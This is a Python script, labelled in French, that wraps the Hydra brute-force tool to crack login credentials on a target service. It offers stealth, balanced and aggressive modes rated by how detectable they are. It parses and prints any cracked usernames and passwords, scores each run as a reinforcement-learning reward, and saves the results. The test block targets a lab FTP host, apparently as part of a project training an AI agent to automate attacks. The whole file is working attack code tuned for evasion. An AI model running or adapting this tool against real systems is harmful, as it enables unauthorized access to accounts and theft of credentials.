#!/usr/bin/env python3

import subprocess
import re
import json
import time
import os

MODES = {
    "stealth": {
        "threads": 4,
        "timeout": 300,
        "label": "FURTIF",
        "detectabilite": 0.25,
        "description": "4 threads, lent, discret"
    },
    "balanced": {
        "threads": 8,
        "timeout": 180,
        "label": "ÉQUILIBRÉ",
        "detectabilite": 0.55,
        "description": "8 threads, compromis vitesse/discrétion"
    },
    "aggressive": {
        "threads": 16,
        "timeout": 120,
        "label": "AGRESSIF",
        "detectabilite": 0.85,
        "description": "16 threads, rapide, très bruyant"
    }
}


def hydra_attack_rl(target_ip, service, port, user_list, pass_list=None,
                    mode="balanced", extra_args=None):

    if pass_list is None:
        pass_list = user_list

    config = MODES.get(mode, MODES["balanced"])

    print(f"\n[HYDRA] ==========================================")
    print(f"[HYDRA] Cible        : {target_ip}:{port} ({service})")
    print(f"[HYDRA] Mode         : {config['label']}")
    print(f"[HYDRA] Threads      : {config['threads']}")
    print(f"[HYDRA] Détectabilité: {config['detectabilite']}")
    print(f"[HYDRA] ==========================================")

    debut = time.time()

    command = [
        "hydra",
        "-L", user_list,
        "-P", pass_list,
        "-s", str(port),
        "-t", str(config['threads']),
        "-I"
    ]
    if extra_args:
        command.extend(extra_args)
    command.append(f"{service}://{target_ip}")

    print(f"[HYDRA] Commande : {' '.join(command)}")

    try:
        result = subprocess.run(
            command,
            capture_output=True,
            text=True,
            timeout=config['timeout']
        )
        sortie = result.stdout

    except subprocess.TimeoutExpired as e:
        print("[HYDRA] Timeout dépassé - Récupération des résultats partiels...")
        sortie = e.stdout if e.stdout else ""
        if isinstance(sortie, bytes):
            sortie = sortie.decode('utf-8', errors='ignore')
    except Exception as e:
        print(f"[ERREUR] {e}")
        return _resultat_vide(target_ip, service, port, mode, config,
                              str(e), time.time() - debut)

    pattern = r"\[(\d+)\]\[(\S+)\].*login:\s+(\S+)\s+password:\s+(\S+)"
    creds   = {}

    for line in sortie.splitlines():
        match = re.search(pattern, line)
        if not match:
            continue

        match_port    = int(match.group(1))
        match_service = match.group(2)
        login         = match.group(3)
        password      = match.group(4)

        if match_service not in creds:
            creds[match_service] = {}
        if match_port not in creds[match_service]:
            creds[match_service][match_port] = []

        entry = {"login": login, "password": password}
        if entry not in creds[match_service][match_port]:
            creds[match_service][match_port].append(entry)

    nb_creds = sum(len(e) for svc in creds.values() for e in svc.values())
    duree    = round(time.time() - debut, 1)

    if nb_creds > 0:
        reward = 100 * nb_creds
        succes = True
    else:
        reward = -50
        succes = False

    detectabilite = config['detectabilite']

    score = 0
    if succes:
        score = min(100, 60 + nb_creds * 20)
    if mode == "stealth":
        score += 5

    print(f"\n[HYDRA] Résumé :")
    print(f"  Credentials : {nb_creds} trouvé(s)")
    print(f"  Succès      : {succes}")
    print(f"  Temps       : {duree}s")
    print(f"  Score RL    : {score}/100")

    if nb_creds > 0:
        print(f"\n[HYDRA] Credentials :")
        for svc, ports in creds.items():
            for p, entries in ports.items():
                for e in entries:
                    print(f"  [{svc}:{p}] {e['login']} : {e['password']}")

    result = {
        "mode": mode,
        "target": target_ip,
        "service": service,
        "port": port,
        "duree": duree,
        "succes": succes,
        "credentials": creds,
        "nb_credentials": nb_creds,
        "detectabilite": detectabilite,
        "features_rl": {
            "reward_brute": reward,
            "score": score,
            "nb_creds": nb_creds,
            "mode_utilise": mode,
            "detectabilite": detectabilite
        },
        "erreur": None
    }

    nom_fichier = "bruteforce.json"
    resultats   = []
    if os.path.exists(nom_fichier):
        with open(nom_fichier, "r") as f:
            try:
                resultats = json.load(f)
            except:
                pass

    resultats = [r for r in resultats if r.get("mode") != mode]
    resultats.append(result)

    with open(nom_fichier, "w") as f:
        json.dump(resultats, f, indent=4)

    print(f"[HYDRA] Résultats sauvegardés → {nom_fichier}")

    return result


def _resultat_vide(target, service, port, mode, config, erreur, duree):
    return {
        "mode": mode,
        "target": target,
        "service": service,
        "port": port,
        "duree": round(duree, 1),
        "succes": False,
        "credentials": {},
        "nb_credentials": 0,
        "detectabilite": config['detectabilite'],
        "features_rl": {
            "reward_brute": -100,
            "score": 0,
            "nb_creds": 0,
            "mode_utilise": mode,
            "detectabilite": config['detectabilite']
        },
        "erreur": erreur
    }


if __name__ == "__main__":
    TARGET    = "192.168.100.12"
    USER_LIST = "/home/kali/ai_project/scripts/user_list.txt"

    print("\n[TEST] Test Hydra RL-Ready\n")

    for mode in ["stealth", "balanced", "aggressive"]:
        print(f"\n--- Test mode : {mode} ---")
        result = hydra_attack_rl(TARGET, "ftp", 21, USER_LIST, mode=mode)
        print(f"Résultat JSON : {json.dumps(result['features_rl'], indent=2)}")
